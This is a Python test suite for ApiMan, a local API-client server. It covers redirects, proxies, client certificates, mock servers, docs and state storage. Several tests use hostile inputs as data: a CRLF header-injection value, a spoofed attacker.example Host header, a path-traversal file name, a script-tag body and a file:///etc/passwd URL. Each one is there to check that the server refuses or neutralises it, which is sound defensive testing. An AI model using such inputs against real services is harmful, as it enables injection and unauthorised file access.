"""Self-check for the server (server.py and backend/). Run: python3 test_server.py  (stdlib only, no network beyond localhost)."""
import base64
import zlib
import concurrent.futures
import json
import os
import queue
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

from backend import (collection_runs, config, headless_run, http_handler, instance, masking, proxy, robot_projects, robot_runner,
                     runs, stores)
from test_git import GitTest  # noqa: F401  (git in the app: run here too, so this stays the one command)
from test_hosting import HostingTest  # noqa: F401  (GitHub/GitLab, clone, remotes, sync)
from test_v3_storage import V3StorageTest  # noqa: F401  (the git layout: Postman v3 folders and YAML environments)
from test_mcp import ClientsTest, ConfigFilesTest, MaskingTest, McpHttpTest, McpStdioTest, McpToolsTest  # noqa: F401  (the MCP server: both transports, AI-app installers)
from test_ai import ErrorsTest, KeyStoreTest, PrivacyTest, ProvidersTest, RoutesTest  # noqa: F401  (AI providers: wire formats, keys, masking, routes)


class Echo(BaseHTTPRequestHandler):
    """Fake target API: echoes what it received; /redirect?to=URL answers 302."""

    def handle_any(self):
        if self.path.startswith("/redirect?to="):
            self.send_response(302)
            self.send_header("Location", urllib.parse.unquote(self.path[len("/redirect?to="):]))
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        if self.path == "/broken":  # promises 1000 bytes, sends 3, then hangs up
            self.send_response(200)
            self.send_header("Content-Length", "1000")
            self.end_headers()
            self.wfile.write(b"abc")
            self.wfile.flush()
            self.connection.shutdown(2)
            return
        raw = self.rfile.read(int(self.headers.get("Content-Length") or 0))
        status = 404 if self.path == "/missing" else 200
        data = json.dumps({"method": self.command, "auth": self.headers.get("Authorization"),
                           "apikey": self.headers.get("X-Api-Key"), "ctype": self.headers.get("Content-Type"),
                           "body_b64": base64.b64encode(raw).decode()}).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    do_GET = do_POST = do_PUT = do_DELETE = handle_any

    def do_HEAD(self):  # promises a body length, sends no body (as HEAD must)
        self.send_response(200)
        self.send_header("Content-Length", "1234")
        self.end_headers()

    def log_message(self, *a):
        pass


def quiet_runs():
    """No run left over from an earlier test: ApiMan runs one at a time, and a stopped run finishes in the background."""
    runs.stop_all_runs()
    end = time.time() + 15
    while time.time() < end:
        with runs.RUNS_LOCK:
            if not runs.RUNS:
                break
        time.sleep(0.05)
    with runs.RUNS_LOCK:
        runs.COLLECTION_RUNS.clear()


def start(handler):
    srv = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


class ServerTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        http_handler.Handler.stores = stores.make_stores(cls.tmp.name)
        cls.app = start(http_handler.Handler)
        config.SERVER_PORT = cls.app.server_address[1]
        cls.echo = start(Echo)
        cls.base = f"http://127.0.0.1:{cls.app.server_address[1]}"
        cls.target = f"http://127.0.0.1:{cls.echo.server_address[1]}"

    @classmethod
    def tearDownClass(cls):
        for srv in (cls.app, cls.echo):
            srv.shutdown()
            srv.server_close()
        cls.tmp.cleanup()

    def call(self, method, path, body=None, headers=None, data=None):
        if data is None and body is not None:
            data = json.dumps(body).encode()
        req = urllib.request.Request(self.base + path, method=method, headers={config.TOKEN_HEADER: http_handler.SESSION_TOKEN, **(headers or {})},
                                     data=data)
        try:
            with urllib.request.urlopen(req) as r:
                raw = r.read()
                return r.status, json.loads(raw) if r.headers.get_content_type() == "application/json" else raw
        except urllib.error.HTTPError as e:
            with e:
                return e.code, json.loads(e.read())

    def send(self, **spec):
        return self.call("POST", "/api/send", spec)[1]

    # ---------- streaming responses (Server-Sent Events) ----------

    def test_server_sent_events_stream_live_and_stop(self):
        class Events(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.0"
            def do_GET(self):
                self.send_response(200)
                self.send_header("Content-Type", "text/event-stream")
                self.end_headers()
                n = 3 if self.path == "/three" else 10 ** 6
                try:
                    for i in range(n):
                        self.wfile.write(f"event: tick\ndata: {{\"n\": {i}}}\n\n".encode())
                        self.wfile.flush()
                        time.sleep(0.15)
                except OSError:
                    pass
            def log_message(self, *a):
                pass
        srv = start(Events)
        base = f"http://127.0.0.1:{srv.server_address[1]}"
        try:
            res = self.send(url=base + "/three", stream=True)
            self.assertEqual((res["status"], res["body"]), (200, ""))
            sid, got, nxt = res["streamId"], "", 0
            first_seen = None
            for _ in range(40):
                st, part = self.call("GET", f"/api/stream/{sid}?from={nxt}")
                got += "".join(part["chunks"]); nxt = part["next"]
                if first_seen is None and "data:" in got:
                    first_seen = part["done"]                   # the first event arrived while the stream was still open
                if part["done"]:
                    break
            self.assertFalse(first_seen)
            self.assertTrue(part["done"]); self.assertIsNone(part["note"])
            self.assertEqual(got.count("event: tick"), 3)
            # an endless stream, stopped
            sid = self.send(url=base + "/forever", stream=True)["streamId"]
            st, part = self.call("GET", f"/api/stream/{sid}?from=0")
            self.assertFalse(part["done"])
            self.assertEqual(self.call("POST", f"/api/stream/{sid}/stop", {})[0], 200)
            st, part = self.call("GET", f"/api/stream/{sid}?from=0")
            self.assertEqual((part["done"], part["note"]), (True, "Stopped."))
            self.assertEqual(self.call("GET", "/api/stream/0123456789abcdef?from=0")[0], 404)
            # a stream nobody reads (its send was cancelled before the id came back) is closed by itself
            from backend import streams as _streams
            old, _streams.UNCLAIMED = _streams.UNCLAIMED, 0.5
            try:
                sid = self.send(url=base + "/forever", stream=True)["streamId"]
                time.sleep(1.2)
                self.assertTrue(_streams.STREAMS[sid].done)
            finally:
                _streams.UNCLAIMED = old
            # without stream: true the whole answer is waited for, as before
            self.assertEqual(self.send(url=base + "/three")["body"].count("event: tick"), 3)
        finally:
            srv.shutdown(); srv.server_close()

    # ---------- client certificates and proxy ----------

    @unittest.skipUnless(__import__("shutil").which("openssl"), "openssl makes the test certificates")
    def test_client_certificates_go_only_to_their_host(self):
        import ssl, subprocess
        d = Path(tempfile.mkdtemp())
        run = lambda *a: subprocess.run(["openssl", *a], cwd=d, check=True, capture_output=True)
        run("req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", "ca.key", "-out", "ca.pem", "-days", "2", "-subj", "/CN=Test CA",
            "-addext", "basicConstraints=critical,CA:TRUE", "-addext", "keyUsage=critical,keyCertSign,cRLSign")
        (d / "san.cnf").write_text("subjectAltName=IP:127.0.0.1,DNS:localhost\nkeyUsage=critical,digitalSignature,keyEncipherment\n"
                                   "extendedKeyUsage=serverAuth\nauthorityKeyIdentifier=keyid\n")
        (d / "client.cnf").write_text("keyUsage=critical,digitalSignature\nextendedKeyUsage=clientAuth\nauthorityKeyIdentifier=keyid\n")
        for who, cn in (("server", "127.0.0.1"), ("client", "ApiMan client")):
            run("req", "-newkey", "rsa:2048", "-nodes", "-keyout", f"{who}.key", "-out", f"{who}.csr", "-subj", f"/CN={cn}")
            run("x509", "-req", "-in", f"{who}.csr", "-CA", "ca.pem", "-CAkey", "ca.key", "-CAcreateserial", "-out", f"{who}.pem", "-days", "2",
                "-extfile", "san.cnf" if who == "server" else "client.cnf")
        run("rsa", "-in", "client.key", "-aes128", "-passout", "pass:correct-horse", "-out", "client-enc.key")
        seen = []

        class Who(BaseHTTPRequestHandler):
            def do_GET(self):
                cert = self.connection.getpeercert()
                seen.append(dict(x[0] for x in cert["subject"])["commonName"] if cert else None)
                self.send_response(200); self.send_header("Content-Length", "2"); self.end_headers(); self.wfile.write(b"ok")
            def log_message(self, *a):
                pass
        srv = ThreadingHTTPServer(("127.0.0.1", 0), Who)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(d / "server.pem", d / "server.key")
        ctx.load_verify_locations(d / "ca.pem")
        ctx.verify_mode = ssl.CERT_REQUIRED
        srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        url = f"https://127.0.0.1:{srv.server_address[1]}/"
        try:
            self.assertIn("certificate", self.send(url=url)["error"])          # our CA isn't trusted yet
            st, res = self.call("PUT", "/api/settings/network", {"caFile": str(d / "ca.pem"), "certificates": []})
            self.assertEqual(st, 200, res)
            err = self.send(url=url).get("error", "")                          # trusted, but no client certificate: refused
            self.assertTrue(err and "CERTIFICATE_VERIFY_FAILED" not in err, err)
            st, res = self.call("PUT", "/api/settings/network", {"caFile": str(d / "ca.pem"), "certificates": [
                {"host": "127.0.0.1", "cert": str(d / "client.pem"), "key": str(d / "client-enc.key"), "passphrase": "nope"}]})
            self.assertEqual(st, 400)
            self.assertIn("can't be used", res["error"])                       # a wrong passphrase is said at Save
            st, res = self.call("PUT", "/api/settings/network", {"caFile": str(d / "ca.pem"), "certificates": [
                {"host": "127.0.0.1", "cert": str(d / "client.pem"), "key": str(d / "client-enc.key"), "passphrase": "correct-horse"}]})
            self.assertEqual(st, 200, res)
            self.assertEqual(res["certificates"], [{"host": "127.0.0.1", "cert": str(d / "client.pem"), "key": str(d / "client-enc.key"), "hasPassphrase": True}])
            self.assertNotIn("correct-horse", json.dumps(self.call("GET", "/api/settings/network")[1]))  # never sent back
            res = self.send(url=url)
            self.assertEqual((res.get("status"), res.get("clientCert")), (200, "127.0.0.1"), res)
            self.assertEqual(seen[-1], "ApiMan client")
            # saved again without the passphrase (the page never has it): kept
            st, res = self.call("PUT", "/api/settings/network", {"caFile": str(d / "ca.pem"), "certificates": [
                {"host": "127.0.0.1", "cert": str(d / "client.pem"), "key": str(d / "client-enc.key")}]})
            self.assertEqual((st, res["certificates"][0]["hasPassphrase"]), (200, True))
            self.assertEqual(self.send(url=url)["status"], 200)
            # a certificate for another host is never shown here
            self.call("PUT", "/api/settings/network", {"caFile": str(d / "ca.pem"), "certificates": [
                {"host": "*.example.com", "cert": str(d / "client.pem"), "key": str(d / "client.key")}]})
            self.assertIn("error", self.send(url=url))
            self.assertEqual(self.call("PUT", "/api/settings/network", {"certificates": [{"host": "bad host!", "cert": "x"}]})[0], 400)
        finally:
            self.call("PUT", "/api/settings/network", {})
            srv.shutdown(); srv.server_close()

    def test_custom_proxy_and_its_bypass_list(self):
        hits = []

        class Proxy(BaseHTTPRequestHandler):
            def do_GET(self):
                hits.append(self.path)  # a forward proxy gets the absolute URL
                body = b"via proxy"
                self.send_response(200); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
            def log_message(self, *a):
                pass
        px = start(Proxy)
        try:
            st, res = self.call("PUT", "/api/settings/network", {"proxy": {"mode": "custom", "url": f"127.0.0.1:{px.server_address[1]}", "bypass": "localhost"}})
            self.assertEqual((st, res["proxy"]["url"]), (200, f"http://127.0.0.1:{px.server_address[1]}"))
            res = self.send(url="http://api.example.test/things?x=1")
            self.assertEqual((res["status"], res["body"]), (200, "via proxy"))
            self.assertEqual(hits, ["http://api.example.test/things?x=1"])
            target = self.target.replace("127.0.0.1", "localhost")            # bypassed: straight to the echo server
            self.assertEqual(json.loads(self.send(url=target + "/direct")["body"])["method"], "GET")
            self.assertEqual(len(hits), 1)
            self.call("PUT", "/api/settings/network", {"proxy": {"mode": "none"}})
            self.assertEqual(json.loads(self.send(url=self.target + "/x")["body"])["method"], "GET")
            self.assertEqual(len(hits), 1)
            self.assertEqual(self.call("PUT", "/api/settings/network", {"proxy": {"mode": "custom", "url": "ftp://x"}})[0], 400)
        finally:
            self.call("PUT", "/api/settings/network", {})
            px.shutdown(); px.server_close()

    def test_mock_server_keeps_examples_to_this_computer(self):
        import http.client, socket as _s
        ex = {"name": "Me", "code": 200, "body": {"token": "SECRET"},
              "header": [{"key": "Access-Control-Allow-Origin", "value": "*"}, {"key": "X-Inj", "value": "a\r\nX-Evil: 1"}, {"key": "X-Ok", "value": "yes"}]}
        col = {"info": {"name": "MockSafety", "schema": stores.SCHEMA_V21}, "item": [{"name": "Me", "request": {"method": "GET", "url": "{{baseUrl}}/me"}, "response": [ex]}]}
        cid = self.call("POST", "/api/collections", {"collection": col})[1]["id"]
        try:
            port = self.call("POST", "/api/mocks/start", {"id": cid})[1]["port"]
            def get(headers=None, conn=None):
                c = conn or http.client.HTTPConnection("127.0.0.1", port, timeout=5)
                c.request("GET", "/me", headers=headers or {})
                r = c.getresponse()
                return r.status, r.read().decode(), dict((k.lower(), v) for k, v in r.getheaders())
            st, body, h = get({"Origin": "https://evil.example"})
            self.assertEqual(st, 200)
            self.assertNotIn("access-control-allow-origin", h)          # the example's own CORS header is never replayed
            self.assertNotIn("x-evil", h); self.assertNotIn("x-inj", h)  # nor a header with a line break
            self.assertEqual(h["x-ok"], "yes")
            self.assertEqual(json.loads(body), {"token": "SECRET"})     # a body saved as JSON is served as JSON
            self.assertEqual(get({"Host": f"attacker.example:{port}"})[0], 421)  # DNS rebinding
            keep = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
            self.assertEqual(get(conn=keep)[0], 200)                     # a keep-alive connection, open before Stop
            self.call("POST", "/api/mocks/stop", {"id": cid})
            with self.assertRaises((OSError, http.client.HTTPException)):
                get(conn=keep)
            # converted to the git layout: the mock follows the new id on the same port; deleted: it stops
            self.call("POST", "/api/mocks/start", {"id": cid, "port": port})
            st, res = self.call("POST", "/api/convert", {"id": cid, "force": True})
            self.assertEqual(st, 200, res)
            self.assertEqual([(m["id"], m["port"]) for m in self.call("GET", "/api/mocks")[1]], [(res["id"], port)])
            self.assertEqual(get()[0], 200)
            self.call("DELETE", f"/api/collections/{urllib.parse.quote(res['id'], safe='')}")
            cid = None
            self.assertEqual(self.call("GET", "/api/mocks")[1], [])
        finally:
            if cid:
                self.call("POST", "/api/mocks/stop", {"id": cid})
                self.call("DELETE", f"/api/collections/{urllib.parse.quote(cid, safe='')}")

    def test_proxy_password_stays_on_the_server_and_each_hop_is_decided_again(self):
        hits = []

        class Proxy(BaseHTTPRequestHandler):
            def do_GET(self):
                hits.append(self.path)
                if self.path.endswith("/start"):  # a proxied host redirecting to a bypassed one
                    self.send_response(302); self.send_header("Location", f"{target}/internal"); self.send_header("Content-Length", "0"); self.end_headers(); return
                self.send_response(200); self.send_header("Content-Length", "2"); self.end_headers(); self.wfile.write(b"px")
            def log_message(self, *a):
                pass
        px = start(Proxy)
        target = self.target.replace("127.0.0.1", "localhost")
        try:
            st, res = self.call("PUT", "/api/settings/network", {"proxy": {"mode": "custom", "url": f"http://me:PROXYPW@127.0.0.1:{px.server_address[1]}", "bypass": "localhost"}})
            self.assertEqual(st, 200, res)
            self.assertNotIn("PROXYPW", json.dumps(res)); self.assertNotIn("PROXYPW", json.dumps(self.call("GET", "/api/settings/network")[1]))
            st, res = self.call("PUT", "/api/settings/network", res)  # saved back as the page shows it: the password is kept
            self.assertEqual(st, 200, res)
            stored = json.loads(Path(self.tmp.name, ".apiman", "network.json").read_text())
            self.assertIn("me:PROXYPW@", stored["proxy"]["url"])
            res = self.send(url="http://far.example.test/start")
            self.assertEqual(hits, ["http://far.example.test/start"])     # the redirect to localhost went direct, not via the proxy
            self.assertEqual(json.loads(res["body"])["method"], "GET")
        finally:
            self.call("PUT", "/api/settings/network", {})
            px.shutdown(); px.server_close()

    def test_docs_never_replace_a_page_apiman_did_not_write(self):
        d = Path(self.tmp.name, "docs"); d.mkdir(exist_ok=True)
        (d / "index.html").write_text("<h1>Hand-written</h1>")
        page = '<!doctype html>\n<html><head><meta name="generator" content="ApiMan"></head><body>x</body></html>'
        st, res = self.call("POST", "/api/docs/save", {"name": "index", "html": page})
        self.assertEqual(st, 400)
        self.assertEqual((d / "index.html").read_text(), "<h1>Hand-written</h1>")

    # ---------- collection docs ----------

    def test_docs_status_hashes_the_page_as_it_was_saved(self):
        # a body with Windows line endings: the saved page and its fingerprint keep them, so it never reads as changed
        from backend import docs
        page = '<!doctype html><html><head><meta name="generator" content="ApiMan"></head><body><pre>a\r\nb\rc</pre><footer>Made with ApiMan on 1/12/2026. Secret-looking values are left out.</footer></body></html>'
        self.assertEqual(self.call("POST", "/api/docs/save", {"name": "Line endings", "html": page})[0], 200)
        self.assertEqual(Path(self.tmp.name, "docs", "Line-endings.html").read_bytes(), page.encode("utf-8"))
        res = self.call("POST", "/api/docs/status", {"names": ["Line endings"]})[1]
        self.assertEqual(res["Line endings"]["hash"], docs.fingerprint(page))

    def test_docs_status_tells_a_saved_page_and_ignores_its_date(self):
        from backend import docs
        page = '<!doctype html><html><head><meta name="generator" content="ApiMan"></head><body>x<footer>Made with ApiMan on 30.11.2026. Secret-looking values are left out.</footer></body></html>'
        self.assertEqual(self.call("POST", "/api/docs/status", {"names": ["Status API"]})[1], {"Status API": None})
        self.call("POST", "/api/docs/save", {"name": "Status API", "html": page})
        st, res = self.call("POST", "/api/docs/status", {"names": ["Status API", "Other"]})
        self.assertEqual((st, res["Other"], res["Status API"]["path"]), (200, None, "docs/Status-API.html"))
        self.assertEqual(res["Status API"]["hash"], docs.fingerprint(page.replace("30.11.2026", "1/12/2026")))  # the date is not the page
        self.assertNotEqual(res["Status API"]["hash"], docs.fingerprint(page.replace(">x<", ">y<")))
        Path(self.tmp.name, "docs", "Mine.html").write_text("<html>mine</html>", "utf-8")  # a page someone wrote is not ours to report
        self.assertEqual(self.call("POST", "/api/docs/status", {"names": ["Mine"]})[1], {"Mine": None})
        self.assertEqual(self.call("POST", "/api/docs/status", {"names": "x"})[0], 400)

    def test_docs_are_saved_into_the_docs_folder_only(self):
        page = '<!doctype html>\n<html><head><meta name="generator" content="ApiMan"></head><body>x</body></html>'
        status, res = self.call("POST", "/api/docs/save", {"name": "../../Shop API", "html": page})
        self.assertEqual((status, res["path"]), (200, "docs/Shop-API.html"))
        self.assertEqual(Path(self.tmp.name, "docs", "Shop-API.html").read_text("utf-8"), page)
        self.assertEqual(self.call("POST", "/api/docs/save", {"name": "x", "html": "<script>evil()</script>"})[0], 400)  # only ApiMan's pages

    # ---------- mock servers ----------

    def test_mock_server_serves_saved_examples(self):
        from backend import mock
        ok = {"name": "Found", "code": 200, "header": [{"key": "Content-Type", "value": "application/json"}, {"key": "Content-Length", "value": "999"}],
              "body": '{"id": 7, "name": "Ada"}', "originalRequest": {"method": "GET", "url": "{{baseUrl}}/users/7"}}
        missing = {"name": "Missing", "code": 404, "body": '{"error": "no such user"}', "originalRequest": {"method": "GET", "url": "{{baseUrl}}/users/0?debug=1"}}
        col = {"info": {"name": "Mocked", "schema": stores.SCHEMA_V21}, "item": [
            {"name": "Users", "item": [
                {"name": "Get user", "request": {"method": "GET", "url": "{{baseUrl}}/users/:id"}, "response": [ok, missing]},
                {"name": "Me", "request": {"method": "GET", "url": "https://api.example.com/users/me"}, "response": [{"name": "Me", "code": 200, "body": "me"}]},
                {"name": "No examples", "request": {"method": "POST", "url": "{{baseUrl}}/users"}}]}]}
        status, res = self.call("POST", "/api/collections", {"collection": col})
        cid = res["id"]
        try:
            status, info = self.call("POST", "/api/mocks/start", {"id": cid})
            self.assertEqual(status, 200, info)
            base = info["url"]
            self.assertTrue(base.startswith("http://127.0.0.1:"))
            self.assertEqual([r["path"] for r in info["routes"]], ["/users/:id", "/users/me", "/users"])

            def get(path, method="GET", headers=None):
                req = urllib.request.Request(base + path, method=method, headers=headers or {})
                try:
                    with urllib.request.urlopen(req) as r:
                        return r.status, r.read().decode(), r.headers
                except urllib.error.HTTPError as e:
                    with e:
                        return e.code, e.read().decode(), e.headers
            st, body, h = get("/users/7")
            self.assertEqual((st, json.loads(body)["name"], h["Content-Length"]), (200, "Ada", str(len(body))))  # its own length, not the saved one
            self.assertEqual(get("/users/me")[1], "me")                       # an exact path beats a :param
            self.assertEqual(get("/users/0?debug=1")[0], 404)                 # the example whose query matches
            self.assertEqual(get("/users/7", headers={"x-mock-response-name": "Missing"})[0], 404)
            self.assertEqual(get("/users/7", headers={"x-mock-response-code": "404"})[0], 404)
            st, body, _ = get("/users", "POST")
            self.assertEqual(st, 501)
            self.assertIn("no saved examples", body)
            st, body, _ = get("/nothing")
            self.assertEqual(st, 404)
            self.assertIn("GET /users/:id", body)
            # CORS only for pages on this computer
            self.assertEqual(get("/users/7", headers={"Origin": "http://localhost:3000"})[2]["Access-Control-Allow-Origin"], "http://localhost:3000")
            self.assertIsNone(get("/users/7", headers={"Origin": "https://evil.example"})[2]["Access-Control-Allow-Origin"])
            # an edited example is served at once
            col2 = self.call("GET", f"/api/collections/{urllib.parse.quote(cid, safe='')}")[1]
            col2["item"][0]["item"][0]["response"][0]["body"] = '{"id": 7, "name": "Grace"}'
            self.assertEqual(self.call("PUT", f"/api/collections/{urllib.parse.quote(cid, safe='')}", col2)[0], 200)
            self.assertEqual(json.loads(get("/users/7")[1])["name"], "Grace")
            status, one = self.call("POST", "/api/mocks/one", {"id": cid})
            self.assertGreaterEqual(len(one["log"]), 8)
            self.assertEqual(one["log"][0]["path"], "/users/7")
            self.assertEqual([m["id"] for m in self.call("GET", "/api/mocks")[1]], [cid])
            self.assertEqual(self.call("POST", "/api/mocks/start", {"id": cid, "port": 80})[0], 400)  # a privileged port
        finally:
            self.call("POST", "/api/mocks/stop", {"id": cid})
            self.call("DELETE", f"/api/collections/{urllib.parse.quote(cid, safe='')}")
        self.assertEqual(self.call("GET", "/api/mocks")[1], [])
        with self.assertRaises(OSError):
            urllib.request.urlopen(base + "/users/7", timeout=2)
        self.assertEqual(mock.MOCKS, {})

    # ---------- sending ----------

    def test_send_forwards_method_headers_body_and_reports_errors(self):
        res = self.send(method="POST", url=self.target + "/x", headers=[["Authorization", "Bearer abc"]], body='{"a":1}')
        self.assertEqual(res["status"], 200)
        echoed = json.loads(res["body"])
        self.assertEqual((echoed["method"], echoed["auth"]), ("POST", "Bearer abc"))
        self.assertEqual(base64.b64decode(echoed["body_b64"]), b'{"a":1}')

        self.assertEqual(self.send(method="GET", url=self.target + "/missing")["status"], 404)  # 4xx is a response
        self.assertIn("Connection refused by 127.0.0.1:1: nothing is listening", self.send(method="GET", url="http://127.0.0.1:1/")["error"])
        self.assertIn("must start with http", self.send(method="GET", url="file:///etc/passwd")["error"])

    def test_binary_body_is_sent_byte_for_byte(self):
        payload = bytes(range(256))
        res = self.send(method="PUT", url=self.target + "/upload", headers=[["Content-Type", "application/octet-stream"]],
                        bodyBase64=base64.b64encode(payload).decode())
        self.assertEqual(base64.b64decode(json.loads(res["body"])["body_b64"]), payload)

    # ---------- redirects ----------

    def redirect_to(self, url):
        return f"{self.target}/redirect?to=" + urllib.parse.quote(url, safe="")

    def test_redirects_keep_credentials_on_same_origin_but_drop_them_cross_origin(self):
        port = self.echo.server_address[1]
        creds = [["Authorization", "Bearer secret"], ["X-Api-Key", "k-123"], ["Accept", "application/json"]]

        same = self.send(method="GET", url=self.redirect_to(f"http://127.0.0.1:{port}/x"), headers=creds)
        self.assertEqual(json.loads(same["body"])["auth"], "Bearer secret")
        self.assertEqual(same["redirectStripped"], [])

        cross = self.send(method="GET", url=self.redirect_to(f"http://localhost:{port}/x"), headers=creds)
        echoed = json.loads(cross["body"])
        self.assertEqual(cross["finalUrl"], f"http://localhost:{port}/x")
        self.assertIsNone(echoed["auth"])     # bearer token not leaked to the other host
        self.assertIsNone(echoed["apikey"])   # nor a custom credential header (allowlist, not denylist)
        self.assertEqual(sorted(h.lower() for h in cross["redirectStripped"]), ["authorization", "x-api-key"])

    def test_https_to_http_redirect_is_refused(self):
        req = urllib.request.Request("https://api.example/a")
        with self.assertRaises(proxy.RedirectRefused):
            proxy.SafeRedirect().redirect_request(req, None, 302, "Found", {}, "http://api.example/b")

    def test_redirect_to_non_http_scheme_is_refused(self):
        res = self.send(method="GET", url=self.redirect_to("ftp://127.0.0.1:1/x"))
        self.assertIn("non-HTTP", res["error"])

    def test_response_that_breaks_off_is_reported_not_dropped(self):
        res = self.send(method="GET", url=self.target + "/broken")
        self.assertIn("broke off", res["error"])

    def test_malformed_send_requests_get_a_clear_error(self):
        self.assertEqual(self.call("POST", "/api/send", [])[1]["error"], "Invalid request")
        self.assertEqual(self.send(method="GET", url=self.target, headers=None)["status"], 200)  # null = no headers
        self.assertEqual(self.send(method="GET", url=self.target, headers=[["only-one"]])["error"], "Invalid headers")
        self.assertEqual(self.call("POST", "/api/collections", [1, 2])[0], 400)

    def test_follow_redirects_can_be_turned_off(self):
        res = self.send(method="GET", url=self.redirect_to(self.target + "/x"), followRedirects=False)
        self.assertEqual(res["status"], 302)

    # ---------- storage ----------

    def test_collections_crud_and_import_validation(self):
        coll = {"info": {"name": "My API"}, "item": [{"name": "r", "request": {"method": "GET", "url": "x"}}]}
        status, res = self.call("POST", "/api/collections", {"collection": coll})
        self.assertEqual(status, 201)
        cid = res["id"]
        self.assertEqual(cid, "My-API.json")
        self.assertEqual(self.call("POST", "/api/collections", {"collection": coll})[1]["id"], "My-API-2.json")

        coll["item"].append({"name": "r2", "request": {"method": "POST", "url": "y"}})
        self.assertEqual(self.call("PUT", f"/api/collections/{cid}", coll)[0], 200)
        self.assertEqual(len(self.call("GET", f"/api/collections/{cid}")[1]["item"]), 2)
        self.assertIn({"id": cid, "name": "My API", "folder": ""}, self.call("GET", "/api/collections")[1])

        self.assertEqual(self.call("POST", "/api/collections", {"collection": {"values": []}})[0], 400)
        self.assertEqual(self.call("DELETE", f"/api/collections/{cid}")[0], 200)
        self.assertEqual(self.call("GET", f"/api/collections/{cid}")[0], 404)

    def test_environments_are_stored_separately(self):
        env = {"name": "Staging", "values": [{"key": "baseUrl", "value": "https://staging", "enabled": True}]}
        eid = self.call("POST", "/api/environments", {"document": env})[1]["id"]
        self.assertEqual(eid, "Staging.json")
        self.assertEqual(self.call("GET", f"/api/environments/{eid}")[1]["values"][0]["key"], "baseUrl")
        self.assertNotIn(eid, [c["id"] for c in self.call("GET", "/api/collections")[1]])
        self.assertEqual(self.call("POST", "/api/environments", {"document": {"info": {}}})[0], 400)

    def test_ids_are_always_valid_case_insensitive_and_never_globals(self):
        mk = lambda name: self.call("POST", "/api/collections", {"collection": {"info": {"name": name}, "item": []}})[1]["id"]
        self.assertEqual(mk("_Internal API"), "Internal-API.json")              # leading _ no longer rejected
        self.assertEqual(mk("internal api"), "internal-api-2.json")             # same name in other case: new file
        env = lambda name: self.call("POST", "/api/environments", {"document": {"name": name, "values": []}})[1]["id"]
        self.assertEqual(env("Globals"), "globals-env.json")                    # never overwrites the Globals doc
        path = http_handler.Handler.stores["collections"].root / "Internal-API.json"
        if os.name != "nt":  # Windows has no Unix file modes
            self.assertEqual(path.stat().st_mode & 0o777, 0o600)                     # new files: owner-only (may hold tokens)
        os.chmod(path, 0o640)
        self.call("PUT", "/api/collections/Internal-API.json", {"info": {"name": "_Internal API"}, "item": []})
        if os.name != "nt":  # Windows has no Unix file modes
            self.assertEqual(path.stat().st_mode & 0o777, 0o640)                     # an existing file keeps its chosen mode
        self.assertEqual(list(path.parent.glob("*.tmp")), [])                   # no leftovers

    def test_head_is_not_reported_as_broken(self):
        res = self.send(method="HEAD", url=self.target + "/x")
        self.assertEqual(res.get("status"), 200, res)

    def test_save_from_a_stale_window_is_refused_not_silently_overwritten(self):
        cid = self.call("POST", "/api/collections", {"collection": {"info": {"name": "Shared"}, "item": []}})[1]["id"]
        req = urllib.request.Request(f"{self.base}/api/collections/{cid}", headers={config.TOKEN_HEADER: http_handler.SESSION_TOKEN})
        with urllib.request.urlopen(req) as r:
            version = r.headers["X-Version"]
        put = lambda body, v: urllib.request.urlopen(urllib.request.Request(
            f"{self.base}/api/collections/{cid}", data=json.dumps(body).encode(), method="PUT",
            headers={"Content-Type": "application/json", "If-Match": v, config.TOKEN_HEADER: http_handler.SESSION_TOKEN}))
        import time as _t
        _t.sleep(0.01)
        with put({"info": {"name": "Shared"}, "item": [{"name": "from window A"}]}, version) as r:  # window A saves
            self.assertEqual(r.status, 200)
        with self.assertRaises(urllib.error.HTTPError) as ctx:                                      # window B, stale
            put({"info": {"name": "Shared"}, "item": [{"name": "from window B"}]}, version)
        self.assertEqual(ctx.exception.code, 409)
        ctx.exception.close()
        self.assertEqual(self.call("GET", f"/api/collections/{cid}")[1]["item"][0]["name"], "from window A")

    # ---------- workspace state (<data>/.apiman/state.json) ----------

    def test_state_round_trip_allowlist_and_owner_only_file(self):
        root = http_handler.Handler.stores["collections"].root
        state_file = root / ".apiman" / "state.json"
        if state_file.exists():
            state_file.unlink()
        self.assertEqual(self.call("GET", "/api/state"), (200, {"state": None}))      # absent -> null

        snap = {"settings": {"theme": "dark"}, "activeEnv": "Staging.json", "history": [{"url": "https://x"}],
                "tabs": [], "layout": "side", "codeLang": "curl", "sizeUnit": "kb", "open": {"a": True}, "diffIgnore": []}
        self.assertEqual(self.call("PUT", "/api/state", {**snap, "oauthTokens": "secret", "outs": [1]}), (200, {"ok": True}))
        self.assertEqual(self.call("GET", "/api/state"), (200, {"state": snap}))       # unknown keys dropped
        self.assertNotIn("secret", state_file.read_text("utf-8"))
        if os.name != "nt":  # Windows has no Unix file modes
            self.assertEqual(state_file.stat().st_mode & 0o777, 0o600)
        if os.name != "nt":  # Windows has no Unix file modes
            self.assertEqual(state_file.parent.stat().st_mode & 0o777, 0o700)
        self.assertEqual(list(state_file.parent.glob("*.tmp")), [])                       # atomic, no leftovers
        self.assertIn("*", (state_file.parent / ".gitignore").read_text())             # git never picks it up
        self.assertNotIn(".apiman", str(self.call("GET", "/api/collections")[1]))        # never listed as a collection

        self.call("PUT", "/api/state", {"codeLang": "python"})                            # whole snapshot replaces
        self.assertEqual(self.call("GET", "/api/state")[1], {"state": {"codeLang": "python"}})

    def test_state_rejects_non_objects_and_oversize_bodies(self):
        for bad in ([1, 2], "x", 3, None):
            status, res = self.call("PUT", "/api/state", data=json.dumps(bad).encode())
            self.assertEqual(status, 400, bad)
